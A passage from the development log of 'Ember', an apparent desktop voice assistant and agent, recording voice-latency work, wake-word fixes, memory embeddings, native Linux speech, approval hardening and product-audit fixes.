| Voice and agent latency | **Built 2026-11-02** (branch `ember-improve/20261102-perf`) | **Measured first** (docs/ASSISTANT.md §1.1, `scripts/perf/latency.mjs`: median and p95 over 13–96 runs of each step, `main` then the branch on the same machine): wake → listening 154 ms; end of speech → transcript 833 ms (the VAD's 0.6 s, 0.7 s after the voice, plus Moonshine's 0.13 s); first token → first spoken audio 994 ms (p95 2.5 s: Piper in WebAssembly takes about 18 ms a character, and a long first sentence was said whole); a typed question → first token 18 ms; task start → first tool call 112 ms, a tool call 112 ms (perceive_window 49 ms; acting is the 350 ms flight before it, and press_keys the 1.5 s stillness before a borrow); the kill switch 6 ms (everything stopped in 8). **Changed:** (1) at a 0.35 s quiet pause the request so far is transcribed ahead of the VAD (`SPECULATE_FRAMES`, app/voice/engine.ts; `speechSoFar()` in app/voice/sherpa.ts), and when the VAD ends it with no sound since, that transcript is sent at once: end of speech → transcript 833 → 721 ms (p95 923 → 775). When a request ends is unchanged (requests said with a pause were cut short exactly as often on the same audio). The transcript is used only when the VAD's own speech ended by the time it was made (`speechEnd()`/`fed()`: soft words after the pause are never lost, review of PR #137), and only for a request of up to 6 s so far (`AHEAD_MAX`: "Ember, stop" after a request is as fast as without it, 758 against 759 ms). Not for a bare name not shown yet, a cut-in, a wake still being checked, a busy room, or a first segment whose transcript made ahead doesn't show the wake phrase. (2) A first spoken clause counts from 18 characters (was 25), and a first sentence said whole is cut at its first clause from 48 (was 90): first token → first audio p95 2,465 → 1,473 ms (median 994 → 1,015, noise). **Tried and not kept:** ending a request that reads as finished at a 0.45–0.51 s pause (another 0.2 s) cut "Turn on do not… disturb" at a 0.5 s pause in the voice tests. **Not changed:** the 1.5 s idle wait before a borrow (a departure above), the 350 ms flight before acting (users see where Ember acts), Ember's voice in WebAssembly (native speech on Linux is phase 1.1's packaging work), idle drawing (648 MB, 29 % of a core on Xvfb; the handle and setup page draw at 5–6 % each: docs/ASSISTANT.md phase 5). No safety check, consent, network call, frozen decision or platform changed; audio stays in memory. |
| Voice on Windows: requests after Ember's answer | **Built 2026-11-03** (branch `ember-improve/20261103-windows-voice`) | **Found** from the owner's report on Windows ("Hey Ember" listens too briefly, has to be said again and again, and after one or two requests none is taken though Ember shows it's listening), reproduced with the engine's fakes and on 33 synthesized voices (32 Kokoro, one Piper) through the real recognizers, natively (sherpa-onnx's C API, as the Windows addon runs) and in WebAssembly. Where Ember can't hear its speakers' stream (Windows, macOS, Linux without `parec`) the microphone hears its voice (the echo canceller doesn't cover Web Audio's playback), and the engine took it for the room and the request. **Changed** (app/voice/engine.ts): (1) what the microphone heard until Ember said it stopped speaking, plus 96 ms (`SELF_LAG_MS`), is left out of how busy the room was before a wake (VO9-3's `busyRoom`) and out of the wake's pre-roll and Voice Match's first look: with it in, a request said softer than "Hey Ember" after a pause, within 3 s of Ember's answer, was dropped (16 of 33 voices heard against 29 now; 28 in a quiet room), and one said within 1.6 s sent Ember's own last words as the request. (2) "Hey Ember" said in a follow-up window makes it a wake's window (`wakeOverFollowUp`): a follow-up hears only the voice that woke Ember within 6 dB, so a "Hey Ember" said again after the answer, and the softer request after it, were dropped while "Listening for a follow-up…" showed (15 → 24 of 33 with a pause, 26 → 31 in one breath); where the recognizer hears another word ("Hey Amber, …") said softer than a follow-up must be, it is taken back. (3) After "Hey Ember." and a pause the VAD heard, in a room that wasn't busy, the request is measured on its own loudness, not the wake phrase's: said 6 dB softer, "And make the text a bit bigger." was ended at its softer words and sent as "And make the text." (the voice tests, in a quiet room too). (4) The bare name: Moonshine writes a lone "Ember." as the name for few voices (4 of 33; "Amber", "Number", "Member", "And?" otherwise), and the check rightly turns "Amber" and "Number" away (taking "Amber" would have woken Ember on "Amber, dinner is ready." for 28 of 33). It now takes "Embra", "Embro", "Embo" and "Emba" said first, and "Member" alone or before punctuation (`MISHEARD_NAME`; not "Member services, how can I help?"): a lone "Ember." shows for 10 of 33, "Ember?" for 8 (was 6), with no new wake on 17 near-miss phrases × 33 voices ("I remember", "Remember me?", "September", "November", "December", "Members only", "My membership", "Timber!", "Number nine"…). "Ember, <request>" is unchanged (17–29 of 33): "Hey Ember" stays the reliable phrase (29–31 of 33). (5) Without the speakers' stream "Hey Ember" now cuts in while Ember speaks (only "Hey Ember, stop" did, so a request said while Ember read its answer out was thrown away): Ember never says the phrase there (`withoutOwnPhrases`), the check must hear the greeting and the name (`CUT_IN_WAKE`: not "Amber", "Emma", "A. M. B.", "they" or "Ember's", and `withoutOwnPhrases` names the phrase, or puts a word between a greeting and the name a full stop separates ("Okay. So Ember can't…"), wherever Ember would say it), and takes back "they remember…", the bare name never cuts in, nothing heard before the page says Ember stopped (plus `SELF_LAG_MS`) is sent, however long that takes, when the page said Ember was speaking (in the tail after it said it stopped no word comes, so the request is sent at once; if one never comes, Ember's voice is taken to end 1.5 s after the cut-in, so a later wake keeps its pre-roll), and words heard then still never count towards a dangerous command. (6) A request under way for 0.5 s when Ember starts speaking over it is kept, not thrown away (`OVER_REQUEST_FRAMES`). (7) Up to three follow-ups in a row (`MAX_FOLLOW_UPS`; it was one, so a third request without "Hey Ember" went unheard). Left as it was: "Okay." or "Fine." in a follow-up while a question is up still ends the window, as voice-answer.ts takes neither as a yes. **Where each applies.** Only without the speakers' stream (Windows, macOS, Linux without `parec`): (1) leaving Ember's own voice out of the pre-roll, Voice Match's first look and the room's loudness, (5), and (6). Everywhere: (2), (3), (4) and (7); a follow-up must still come near the wake phrase's loudness, not a softer request's after it. Linux with speaker rejection keeps its pre-roll, busy room and cut-in as before (unit tests with the speakers' stream pin them against main's engine). Near misses (8 phrases × 33 voices) came out the same before and after: none sent but "Hey Amber, dinner is ready" (4 of 33 in a quiet room, 2 after Ember's answer); with (4) and 9 more near misses, 17 phrases × 33 voices: none new. |
| Better recall (memory embeddings) | **Built 2026-11-03** (branch `ember-improve/20261103-memory-embeddings`) | docs/MEMORY.md step 8. **Model:** all-MiniLM-L6-v2 int8 (23 MB, Apache-2.0), pinned by SHA-256 in `app/voice/models.ts` (`MEMORY_MODEL`: the .onnx and its vocab.txt, from Hugging Face at a fixed revision), chosen over gte-small, bge-small-en-v1.5, e5-small-v2, snowflake-arctic-embed-xs and multilingual-e5-small on a benchmark of 80 facts and 122 questions (`test/fixtures/memory-bench.json`; docs/MEMORY.md §2 has the table). **Runtime:** onnxruntime-web 1.23.2's WebAssembly (already shipped for Voice Match: no new dependency, no native module) on one thread in a new utility process, "Ember memory" (`dist/app/memory-embed.cjs`), started on first need and ended after 5 idle minutes; the WordPiece tokenizer is TypeScript, checked against Hugging Face's. **Recall:** a question's 8 nearest facts at cosine 0.2 or more go to `recall()` as `semantic` (walk seeds and a 0.6 share of the score): other-words questions found first 9% → 83% of the time, in the first five 11% → 86%, with at most one fact found by meaning alone (`SEMANTIC_ALONE`: a request about nothing remembered gets 1.3 facts, 0.5 by words alone, against 3.2 with no limit, which found 96% in the first five); own-words questions unchanged at 100%; without the model recall is byte for byte what it was (pinned by hash). **Storage:** `memory-vectors.json` (0600, int8, atomic, keyed by fact, text hash and model), dropped with a forgotten fact, deleted by Forget everything, sign-out and Remove. **Network (a new download host):** the model comes from Hugging Face, `huggingface.co`, redirected to its CDN `*.hf.co`, only after the user's click, pinned by SHA-256 like every model. Kept there rather than re-hosted on the project's GitHub release, because uploading release assets is the owner's release step (docs/DEVELOPING.md §15); re-hosting later changes only `MEMORY_MODEL`'s URLs. CLAUDE.md's network rule and README name the host. **Consent:** a download prompt in Settings › Memory while memory is on (the click is the agreement, as for the speech models), not a change to memory's note; `features.memory: false` covers it. The kill switch stops indexing and ends the process (`memory` part). |
| Native speech on Linux | **Built 2026-11-03** (branch `ember-improve/20261103-native-linux-speech`) | **Departure from §2 "Voice"** (sherpa-onnx WASM on Linux, because the native addon needs glibc 2.32): the RPM and the AppImage now run listening and Ember's voice on sherpa-onnx 1.13.8's own prebuilt C API (`libsherpa-onnx-c-api.so`, `libonnxruntime.so` 1.28.2) through koffi, from `resources/voice-native`, with WebAssembly as the fallback. **Why:** it is the largest single speed-up docs/ASSISTANT.md phase 1 found, the prebuilt libraries need only GLIBC_2.17, GLIBCXX_3.4.19 and CXXABI_1.3.7 (inside RHEL 8's limits, so nothing is built), and they are libraries loaded with koffi, not Node addons (`ember.nativeModules` stays `[]`). **Packaging:** `CAPI_RELEASE` (app/voice/models.ts) pins the archive and each library by SHA-256; `scripts/voice/fetch-capi.mjs` fetches and checks them (`npm run package`, CI), stage.mjs copies only matching bytes and adds their notices (Apache-2.0 with Eigen's MPL-2.0 and eSpeak NG's GPL-3.0-or-later, ONNX Runtime's MIT and notices) to THIRD_PARTY_NOTICES; `npm run check:symvers` and rebuild-el8.sh check them; the RPM generates no requires or provides for them (`rpm -qpR`). Nothing is downloaded at run time. **Choice** (`capiChoice`, app/voice/runtime.ts): native when the libraries are there and the processor has `CAPI_CPU_NEEDS` (none for 1.13.8: disassembled, its AVX/AVX2/AVX-512 code is all in MLAS kernels onnxruntime picks from CPUID), WebAssembly otherwise or with `EMBER_VOICE_BACKEND=wasm`; a library that doesn't load gives WebAssembly in that process, and a process that dies loading restarts on WebAssembly (`voice.native_failed`, as on Windows and macOS). Logged as `voice.backend`; `ember doctor` shows **Speech**: "On this computer (native)". The natural voice stays off on Linux (`VoicePlatform.naturalVoice`). Windows and macOS are unchanged. **Measured** (2.1 GHz Xeon, 4 vCPUs, load average 4–6 from other work; `scripts/perf/latency.mjs`, median / p95, WebAssembly → native): first token → first audio 733 / 1,280 → 352 / 626 ms; a first chunk's audio 553 / 980 → 202 / 347 ms; the voice's cold start 1,706 / 1,726 → 1,463 / 1,478 ms; listening's load 2,056 → 1,505 ms; wake → listening 152 / 844 → 148 / 165 ms; end of speech → transcript 725 / 755 → 715 / 785 ms (the VAD's silence; Moonshine is made ahead either way). `scripts/voice/bench.mjs` (5 runs): listening real-time factor 0.220 / 0.230 → 0.077 / 0.096, Piper's first audio 460 / 531 → 130 / 148 ms, its real-time factor 0.348 / 0.426 → 0.114 / 0.123. **Size** (built with `npm run package` in `rockylinux:8`, without the SSH Node runtimes, the same in both): RPM 289.8 → 298.2 MB, AppImage 312.8 → 322.2 MB; 32 MB installed. **CI:** the `el8` job runs the voice suite on both builds; the `package` job checks the libraries' glibc needs, `rpm -qpR`, that they load in the installed Ember, and that the installed RPM and the AppImage choose native. No consent, safety check or network call changed; audio stays in memory. |
| Tasks settle when they end | **Built 2026-11-03** (branch `ember-improve/20261103-task-settles`) | **Found:** the owner said "close Microsoft Edge" on Windows; Ember asked, they allowed, Edge closed, and the bubble kept "Working · Thanks! Carrying on." (the handle the task's name, the ring its busy pulse) for good. The Confirmer's answer bubble belongs to no presenter: a task that works in the corner ends on its card, so once the conversation's reply had gone (the question came seconds later, after the accessibility bridge's first start) nothing took the answer down; an expired question or "Not now" left "Okay, I won't." up the same way. **Now:** `ConfirmerTiming.afterAnswer` runs `ANSWER_MS` (1.5 s) after an answer; main's `afterAnswerPatch` shows again what the question covered or held off (`BubbleOwner.afterAnswer`, through `AgentHost.afterAnswer`), else empties the bubble. A conversation turn that ran only steps is hidden at its end, and an answer that comes whole (no deltas) is an answer (mood idle, Ember's title), not "Working · Thinking…". A worker whose own step closed its window (its element gone, the window not found at its key) is told `WINDOW_CLOSED_BY_TASK` (finish, and never carry on in another window) only when that was the task's own window and its app opened nothing in its place. The task's own window is the first non-dialog window it read (the user's, where tasks start), moved to a non-dialog window of another app as soon as the task acts there (it switched to or opened the app it works in), never to a dialog or another window of the same app. One rule for any other window that closes: a note that sends the task back names only a window of the closed window's own app that the task itself perceived (not one it only saw in list_windows, which lists the user's own windows too) and that is still open (its own window first), never by process alone (UWP frames share ApplicationFrameHost's, Explorer's dialogs explorer.exe's); a dialog's says carry on (`dialogClosedNote`; never list_windows), another window's is neutral (`otherWindowClosedNote`: Preferences, a second Edge window); with none, `WINDOW_CLOSED_BY_TASK`. A window the app opened in place of the task's own (Start Center → document) is named (`windowReplacedNote`) only when a listing taken just before that click tells it apart from windows already open (taken during the step's 350 ms arrival pause and kept only once the step runs; 2.4 ms p50, 39 ms max over AT-SPI here). A turn that said its answer before its tool shows that answer at its end, not "Working". Eval script steps take an optional `result` regex. Tests: task-settles.test.ts (every way a task ends), worker-tools.test.ts, sidecar-host-window-closed.test.ts, eval `editor-close-window`. |
| Voice personalisation | **Built 2026-11-03** (branch `ember-improve/20261103-voice-personal`, PR #145 with its review's fixes) | Owner's request: voice that keeps recognising them better and predicts what they'll say next (docs/ASSISTANT.md §7). **Voice Match adapts** (app/voice/adapt.ts): from verified requests (never spoken answers) with 2 s of voice or more that matched by 0.08 over the threshold, one voice throughout, with no stranger turned away, no locked question, no stop and not Ember's own voice in the last two minutes, at most one a minute; a weighted mean of the enrolment (×4) and the last 24 samples, at most 0.02 a step, within 0.95 of the enrolment; the gate then asks 0.75 + up to 0.03 of the learnt print, and of the enrolment 0.74 to be heard and 0.75 (its own threshold) to be verified. LibriSpeech dev-clean, 40 speakers: same room heard FRR 8.4 → 7.8 %, FAR 3.0 → 1.8 % (verified 8.8 %, 1.7 %); another microphone (200 Hz–5 kHz, 30 dB SNR) FRR 52.2 → 50.9 %, FAR 1.6 → 1.5 %; a drift attack of 200 crafted samples per pair let 3.1–4.0 % be heard and 3.0 % (the baseline) be verified (98 % without the limits). Settings › Voice: Keep learning my voice (on), Reset to my enrolment; voiceprint.json (0600) gains the anchor and up to 24 prints, numbers only (an older Ember reads the new file as no voiceprint). **Personal vocabulary** (app/main/personal/correct.ts): the transcript corrected after Moonshine against Ember's name, installed apps, memory's `user` names (in force only), learnt corrections and the suggestions shown; nothing but Ember's name in a risky request or one that addresses someone (a name there would change who gets it); a person's name from memory only in a request that just looks something up (find, who, what, where…), never in "ask…", "add…" or "book lunch with…"; a correction that would make a request risky is undone (policy gets the raw words); never a common word; counts only in the log. Name requests' word error 34.4 → 31.1 % (lexicon) → 27.8 % (after "That's not what I said" on a first take), the voice tests' 12.3 → 11.6 %. Learn my words keeps corrections in words.json (0600), never all-common words, a changed verb or a number word. **Predictions** (predict.ts): local rules, chips under the bubble's answer and in the Ask box ("Ember suggests"), never risky unless built from the user's own risky request; a chip is the user's choice of Ember's words (`suggested`), never their own words for a command; the follow-up window 12 s after a reply that asked something (wake unchanged). **Consent:** `CONSENT_VERSION` 1 → 2 (owner decision on review of #145): "Before Ember starts" and the microphone's card say that a taught voice keeps a voiceprint refined from the owner's requests (numbers, never audio) and that the words the user corrects are kept, on this computer until forgotten; everyone is asked again. Forget my voice deletes voiceprint.json and words.json. **Not here:** model-made predictions (local rules only); the corner card in the no-compositor fallback shows no suggestions; keyword-spotter custom keywords (would change wake behaviour). |
| Linux screen-lock discovery recovery | **Built 2026-11-03** | Retry absent or temporarily unavailable logind session discovery 5 s after each attempt, then read the recovered session and keep one idle monitor. Stop cancels retries; a failed monitor retains the 5 s polling fallback. Fake-runner regressions cover startup recovery, terminal-only sessions, monitor failure and cancellation. Real GNOME/Xorg lock and user-switch testing remains required. |

#### Action approval binding (2026-11-03 safety review)

Removed menu-label approval carryover, which could reuse a risky approval in another window without consulting policy. Accessibility, borrowed-pointer and keyboard actions now bind the semantic window tree and target contents and check them after waits, aborting on changed or unreadable context. Tool-level regressions cover cross-window and same-window menu retries, changed dialog consequences and controls, text added during approval or lease waits, changes during pointer movement, and Enter on a changed dialog.

### Voice cancellation and identity revocation (2026-11-03)

M8 Voice Match review SR-1/SR-2: Stop and owner replacement now revoke pending wake, whole-request and post-wake verification. A main-owned generation also rejects already-queued IPC requests and learning samples, with no time-based grace period. Routine adaptation refreshes preserve the identity and finish each pending request against its captured verification configuration. Thresholds, enrolment anchors and voice trust rules are unchanged. Regression tests cover cancellation, replacement/removal, off/on, late completions and fresh requests.

### Remote command completion status (2026-11-03)

M12 review: removed the obsolete terminal exit-marker parser, which let command output replace the real process's exit code. Remote completion now uses only the child process's exit code and signal, as the shared launchers already do. Regression tests cover forged stdout/stderr markers, split chunks and pipe/Linux PTY/macOS PTY launches. Real Linux loopback SSH reproduced both false codes before the fix and passed after it (13 passed, one system-policy case skipped); native macOS SSH is unverified.

### Reliability follow-up and beta preparation (2026-11-03)

- Worker state and lifecycle: hold the existing re-entrant window lease around a toggle's fresh context/desired-state read and action; Stop/deadlines bound pending session creation, tool verification and sending. Late sessions are disposed without receiving work, and queued tasks regain their slots. Approval, context-change and cancellation checks remain enforced.
- Conversation: match spoken ownership to the request that actually starts; retire interrupted answer callbacks, buffered chunks and acknowledgements. Playback events carry the hush generation so an old completion cannot open a newer follow-up. Ordinary short negative clarification replies are preserved; formal approvals still go through the same question-bound rules. Background task results keep their cards without cutting a foreground answer. Physical playback and actually-heard-content measurement remain native gates.
- Existing PRs: reapplied #106's bounded stable window walk and #98's one-week too-slow Kokoro verdict in the current code; reconciled #99/#114 in [docs/PR-RECONCILIATION.md](docs/PR-RECONCILIATION.md) without adding a second MCP runtime or enabling unverified hosted connectors.
- Windows safety vocabulary: native testing found “Stored Usernames and Passwords” and “Address Bar” outside the old patterns. Both names now receive the same protection as the older variants. Test fixtures own their classic console, Notepad and Explorer windows and do not depend on the user's default console or environment.
- Extensions: align admitted dotted tool names, retain complete descriptions for consent pins/live checks, and give provider-appropriate authentication advice. Home accurately distinguishes supported MCP plugins from unavailable hosted connectors.
- Release preparation: app and npm launcher are 0.1.1 with matching notes. Publishing remains separate from local implementation and validation; no release claim is made by this entry.

### Review fixes (2026-11-04)

Nine reviewers read `main` at 6b75bf38; each item here was checked against the code. Memory, the reconnect's account lookup, the workspace library and model calls now fail without losing data or holding Project's controls. The action limit is now one count across tasks, as §5 states it: a runaway task can use up the minute for another task, which is the safer failure. The command reviewer's session runs `verifySessionTools`, `tailscale` is classified, the handle's face rests once dozing and settled, and a question no longer hashes every fact. A short spoken yes on a risky step (the owner decision of 2026-11-03) is unchanged.

### Update notices and the voice's source (2026-11-05)

Owner decision. Opt-in update notices (app/main/updates.ts): one unauthenticated request a day to GitHub's releases list, once `settings.updates` is on with its own consent, off under `features.updates` and LOCKDOWN. It only tells; it installs nothing while packages are unsigned. Each release now also attaches the checked `source-*.zip` archives for sherpa-onnx, eSpeak NG and piper-phonemize (GPL-3.0 section 6), so the source no longer depends on third-party repositories staying up.

### A voice conversation (2026-11-05)

Owner decision, replacing the 8 s follow-up window and Voice Match as a gate (§2 Voice): "a voice agent needs to be continuously listening … if the current responding to only my voice is causing this problem, get rid of it." Found on the owner's Windows laptop (Realtek microphone array): 45 of 112 wakes and requests in one evening's log turned away, the owner's own at 0.50–0.74 against 0.75 (measured on 2.5 s of clean LibriSpeech; real requests are about 1 s). **Voice Match** decides only what a voice may approve: `rejected` still ends task trust and locks a question, then the request is heard, unverified. The first look at the wake phrase is gone. **A conversation** (`voice.conversation`, on by default, `CONVERSATION_IDLE_MS` 30 s): no name, turn limit or loudness test, stays open while a reply or a task is at work. **Cut-ins:** Chromium's AEC took Ember's own voice to 1–2 dB under the room at 96 % volume, with no VAD onset (scripts/voice/echo-check.mjs), but also took a second voice with it: "Wait, tell me about the weather instead." came through as "Other in step.", 3.5 s late. Ducking at the first VAD frames fixed both: cut in at 1.3 s after the sentence began, "Which tell me about the weather instead?", 0 self-interruptions in a full reply. Echo safety on other hardware: `spokenByEmber` and a learnt loudness (`ECHO_MARGIN`). Measured with Windows' speech through the same speakers, not a person. **Turns:** `AgentHost.ask` `replaces` aborts the reply on its way (`Conductor.replaceTurn`, no "Stopped") and sends the new words with a host-written line, so the prompts stay byte for byte; tasks go on, on their workers. **Other sound:** Windows output level through system audio loopback (-109 dB quiet, -13 dB playing), only while a conversation is open; macOS has none yet. **Recognizer:** Moonshine v2 base. **Wake:** `CALLED_AS_WORD`, `nameOnItsOwn`, `NAME_FIRST_FRAMES`. `CONSENT_VERSION` 6.

### Everyday browsing without asking (2026-11-05)

Same report: with every switch on, Enter in Edge's address bar still asked as a field that may send. **Widened** §2 Approvals (`Risk.plain`) by two more allow-lists that fail closed: `goesSomewhere` (one-line fields named search, address, URL or location, outside a dialog) and `BROWSER_KEYS` (moving between a browser's pages and tabs), plus Ctrl+W where the user's own words say close. A page's document with the keyboard and no editable state isn't a field (`notEditable`). A page's link is content (`linkCommands`). **Tightened:** every button on a checkout, payment or billing page asks (`PAYMENT_PAGE`), after "Activate now" went unconfirmed on GitHub's checkout (audit of 2026-11-01).

### Light mode (2026-11-05)

Owner decision, replacing "dark only". `settings.appearance` (system, light, dark; system by default) sets `nativeTheme.themeSource`. Content windows (`html.content`) take ember.css's light tokens through `prefers-color-scheme`, measured by light-mode.test.ts. The floating layer stays dark, because it sits over any app and its labels are measured against that.

### Hear me more clearly (2026-11-05)

Departure from §2's offline Moonshine, as an option. Owner's report: what Ember showed wasn't what was said. On 240 synthesized requests as a laptop hears them, Moonshine base got 6.0 % of words wrong (8.4 % in Hindi-accented voices), Parakeet TDT 0.6B v2 2.8 % (3.8 %) for about 0.2 s more a request and 550 MB more memory (docs/ASSISTANT.md §10). `voice.clearHearing`, off by default, a 482 MB pinned download after the user turns it on, native builds only; Moonshine stays the default and does every quick check.

### Web pages that live on their own (2026-11-05)

Same report: every click on a YouTube result was refused, since the 2026-11-03 check on repeated names and the binding of a step to the whole tree can't hold on a page with a preview playing. A step that asks nothing in a web page, outside a dialog and with no risky word, now needs only its window and the object itself (`livingPage()`, worker.ts). A question still binds to the whole tree. Checked on real YouTube in Edge: the first result opened in one click.

### Supertonic (2026-11-05)

Owner's choice by ear of six voices and then all ten of Supertonic 3's: its fifth, as a third value of `voice.naturalModel`, downloaded after an explicit choice, on the native addon only. On a laptop that refuses Kokoro at 0.78 of real time it comes to 0.25–0.33. Its weights are under the BigScience Open RAIL-M licence. **Before a public release:** ship a copy of that licence and its notices, put its use restrictions (Attachment A) in terms users agree to and tell them so, have a lawyer read restriction (l), medical advice, against a general assistant, and credit Parakeet (CC-BY-4.0).

### First-run connection (2026-11-06, FE #2–#6)

Audit FE #2 and #3 (own provider offered in setup; failure actions by reason) are implemented in full, #4 (models reviewed before the first request, premium multiplier shown), #5 (a text-only task model is explained, never an empty selector) and #6 (a failed setup fix is shown in its row). No §2 decision changes: the provider's consent card, key store and test are the existing ones (FEATURE_CONSENT_VERSION.provider), driven from first run. The own-provider step is an optional detour at step 3 (like the character and about-you steps), so the six-step route is unchanged.

### Product audit fixes (2026-11-07)

A product audit read `main` at 4d64d3a (0.1.1) in 13 areas: first run and setup, Home, the companion and Ask,
listening, speaking, tasks and approvals, safety and privacy, commands, WSL and SSH, models, providers, extensions and
projects, memory, accessibility and copy, reliability and platform, and install, docs and developer experience. For
each, an auditor read the code and walked its journeys as a first-time person, as an everyday user and with things
going wrong, probing the live app under Xvfb with the mock model and rendering the built pages in Chromium where that
helped, and reported findings with file and line evidence. An adversarial verifier per area then tried to refute each
one, set its own severity and added what the auditor missed. Of 139 findings, 109 were confirmed and 30 confirmed in
part, none refuted, and the verifiers added 28. The 167 went into 13 work packages in two lanes (overlapping findings
into one package): 149 are fixed, 15 partly and 3 skipped. Each fix is pinned by unit, renderer or source tests, and
UI changes were checked in real renders (light, dark, narrow widths, Larger text and forced colours where they apply).

**First run, Home and the companion.** First run, Home and the bubble name the model service actually in use (the
user's own provider, the organisation's service or a lockdown), not always Copilot: "Locked by your organisation" with
no Connect button or raw policy error, a failing provider led by its own details, keyless local servers (`keyNeeded`),
and `stillWaiting()`/`noticeTitle` by service. A returning user whose consent is out of date opens at the consent step
with what changed since their version (M8.8: `CONSENT_CHANGES`, one line per bump, checked against the full text). The
setup check has Check again (a fresh pyatspi probe), uses first run's state words with Copy in Home, and counts a row
that holds Ember back as one to fix in Home and `ember doctor` (M9.3). Home shows the latest 6 messages
(`CONVERSATION_SHOWN`, was 30: at 760×640 with 30 messages the composer moved from 4,195 px to 1,361 px down and from
60 to 27 Tab presses), keeps the composer in view as a reply grows, and stays page content with no inner scroller.
Stop response reports whether anything was under way, the 10 s stall is heard once by screen readers
(`BubbleState.stalled`, `stalledStep()`), restored lines are marked only in `getTranscript()`'s copy and never saved,
New conversation asks first and a refused send says why (`composerRefusal()`). Task activity keeps keyboard focus
across redraws; Search reads a setting's words as shown (`shownText`); What Ember did pages through the whole audit
(`activityLines()`, `recentLimit()`, `AuditLog.recent` past its 500-entry cache) and keeps its lines when a read
fails; Projects and reminders follow the one-prominent-button and fold-chevron rules, and no pane reflows sideways at
304 px. Ask opens clear of the bubble (the overlay reports the bubble's box; `openingBounds`/`clearOfBubble`), takes
clicks on Linux only on what it shows (an X input shape through the platform shaper), leaves Esc and ↑/↓ to a
composing input method and says before a request is typed that Ember can't answer yet (`AskContext.unavailable`). The
no-compositor corner card (M1.3) grows to 640 px for any question and holds every answer but Not now while its
sentence can't show (`waitsForRoom`). The handle says "Finish setting up" until first run is done.

**Voice.** Teaching Voice Match hears "Ember, stop" (`VoiceEngine.stopsOnly`), ends at `ENROL_LIMITS` (45 s quiet, 180
s in all), on the kill switch and when Home closes, and says how it ended (`VoiceMatchStatus.ended`). Listen once's 8
s is a deadline for speech to start, capped at 20 s from the press (`MANUAL_MAX_MS`); it reports a microphone sending
exact zeros and hushes Ember first. A request that trails off after "the" or "and" is held 0.9 s (`trailsOff`,
`TRAIL_HOLD_MS`: the trailing half of docs/ASSISTANT.md phase 1 item 5), and the models' download can be cancelled.
The owner decisions of 2026-11-05 (Voice Match never decides who is heard; over other sound only the name or the
owner's voice counts) are kept. Spoken text (`spokenText`) says lists, numbered steps, money, clock times, paths and
"~" for the ear and drops emoji; pieces are at most 120 characters (`CHUNK_MAX`) and synthesis runs at most about 8 s
ahead of playback. The first sound of the audit's long answer went from 1,892 to 500 ms and a cut-in from 1,451 to 873
ms; warming the voice at the ask box and at a request's start took a cold first sound from 2.7 to 1.9 s. Never hushes
at once, the handle has Stop speaking (not the kill switch), Kitten failures and slow timings offer Try again, replies
in other languages go to a local system voice for that language or aren't said, and Settings › Voice has Speaking
speed (`voice.rate` 0.8–1.4) and Hear Ember.

**Tasks, safety and commands.** An unanswered question now ends its task as a retryable stop (`endedBy: "expired"`,
with Try again and a notification when the user is away), and a bare "try again" carries the failed task's own words
(`TaskManager.askedWith`). The actions-a-minute limit (M8.1) paces steps instead of refusing them
(`PolicyEngine.paceMs`; refused attempts no longer count). Unasked or steered questions quote the user's words as
their task line, a refused spoken yes keeps the key hint under its note, outcomes use the card's words, worker tool
failures are logged and explained, the command review's words leave the journal (sizes only), and a typed "stop" pulls
the kill switch while a task is at work (M8.9). Users can turn screenshots off for tasks (`settings.screenImages`,
Home › Apps & privacy; the admin's `features.screenImages: false` forces it off), and every screenshot is audited
before it is sent (event `read`, kind `screenshot`, app and size only; M8.6). Commands (M12): the session's first run
gets its window's real fit (`defaultFit`) instead of 100×30; `if`, `for`, `while` and `until` on sh and bash command
lines are read through as in scripts (`readThrough`, `withoutReadFlow`), on the PC and in the SSH remote's gate alike
(narrowed in the sixth round and, for loops, taken back to main's after it: below), which also closes two bypasses
(a loop over PATH-like names asks; a nested `zsh -c` short form is no longer read
through); "You didn't ask for this." is kept for words that ask for nothing of the kind (`LINES.inexact` for words of
the right kind); every risky card looks risky; pre-8.5 SSH question cards say where the answer goes; and a host whose
name can't be found on first add isn't kept.

**Models, extensions, memory and reliability.** Before connecting to a model server on this computer, Ember asks the
provider service for Test connection's one GET (`probeProvider`/`providerDown`) and retries like an offline start if
nothing answers; Test connection names up to 50 listed models. Copilot's built-in marketplace reaches Home as built
in, with no Remove; extensions have a Use extensions switch and a not-connected state. Project failures carry the
error's type and status into `friendlyError`'s sentences, and minimising or hiding settings no longer aborts project
work. The update check persists its last look (`updates.checkedAt`), so it keeps to once a day across restarts.
Memory's guard refuses secrets however they are phrased, and the commands and log redactors know today's API key
shapes (`TOKEN_SHAPES`). `MemoryOwner` says why memory is paused; summaries and reflections record `derivedFrom` and
go with their fact; every Forget can be undone for 60 s; `forget_memory` needs the user's own words (`asksToForget`);
remember and forget requests made while memory isn't in force are answered truthfully in code; the profile goes with
each request (`requestContext`, `profileFacts`); a changed preference closes the older fact. The spoken interview
keeps just the name (`nameFrom`), a Forget reopens what a fact replaced only within `FORGET_THAT_MS`, recall over
5,000 matching facts went from 97–135 ms to 15–23 ms with bit-identical scores, and a reconnect that finds the same
account keeps Home's draft, focus and a Better recall download (`MemoryEpochAccount`, `memoryWanted`). The Copilot
runtime is pinged every 2.5 s while work is under way and every 20 s at rest; each start step has a time limit (30,
20, 20 and 30 s), logged as `agent.start_failed` `{ why: "timeout", step }` and retried like a 5xx. The accessibility
helper's restarts back off from 2 to 60 s. Faces at rest are drawn about 6 times a second (`restingGap`,
`frameSeconds`), the main process's frame loop drops from 60 to 10 Hz after 2 s still, and the whole tree at rest
measured 8.7–10.1 % of a core on Xvfb (was 11.4–15.2 %). The pyatspi probe runs in the background after its first
answer, and a run marker (`run.json`, 0600) logs `app.previous_run_ended` and shows a note in Home after an unclean
exit.

**Install and docs.** README, docs/DEVELOPING.md, the npm launcher's README and the RPM's `policy.README` match what
0.1.1 ships: what Ember needs and what its first start asks, the AppImage carrying its models and needing fusermount,
the optional downloads with their sizes and hosts, and all 15 `features` keys with the seven that lock a 0.1.0 Ember
down. The npm launcher runs the setup check attached, reports an Ember that fails to start and removes older cached
versions; clicking the new-version notification opens Home's Updates section. CHANGELOG.md's 0.1.0 section is the
published text again, and 0.1.1 has its own sections, a Getting it list and the administrators' line, guarded by
docs.test.ts, which also pins 0.1.0's section to the published text (install-docs-4 and -v1, which the docs package
skipped because it could not edit CHANGELOG.md, were done afterwards with these notes, so of the 3 skipped only
memory-10 is left).

**Consent.** `FEATURE_CONSENT_VERSION.memory` went from 3 to 4: memory's note now says what goes to Copilot with every
